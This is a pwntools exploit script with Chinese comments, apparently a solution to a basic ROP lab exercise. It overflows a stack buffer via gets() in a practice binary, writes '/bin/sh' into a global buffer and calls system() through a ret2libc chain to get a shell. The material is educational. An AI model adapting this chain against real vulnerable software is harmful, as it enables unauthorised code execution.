#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ret2libc2  (实验 2A 基础 ROP 第 5 题)

防护: NX enabled, 无 canary, 无 PIE。
漏洞: main() 中 gets() 栈溢出。
利用: 有 system@plt, 但程序里没有 "/bin/sh"。先用 gets() 把 "/bin/sh"
      写入可写全局缓冲区 buf2, 再用 "pop ebx ; ret" 平衡堆栈, 最后调用
      system(buf2)。

用法:
    python3 exp.py          # 交互式 shell
    python3 exp.py "id"     # 自动化验证
"""
from pwn import *
import sys

context.log_level = 'error'
context.arch = 'i386'

gets_plt   = 0x08048460
system_plt = 0x08048490
pop_ebx    = 0x0804843d    # pop ebx ; ret
buf2       = 0x0804a080    # 可写全局缓冲区
offset     = 0x6c + 4      # 112

sh = process('./ret2libc2')

# ROP 链: gets(buf2) -> pop ebx(平衡栈) -> system(buf2)
payload = flat([
    b'A' * offset,
    gets_plt, pop_ebx, buf2,
    system_plt, 0xdeadbeef, buf2,
])
sh.sendline(payload)
sh.sendline(b'/bin/sh')    # 第二次 gets 把 "/bin/sh" 写入 buf2

if len(sys.argv) > 1:
    sh.sendline(sys.argv[1].encode())
    sh.sendline(b'echo __PWN_DONE__')
    print(sh.recvuntil(b'__PWN_DONE__', timeout=10).decode('latin-1', 'ignore'))
else:
    sh.interactive()
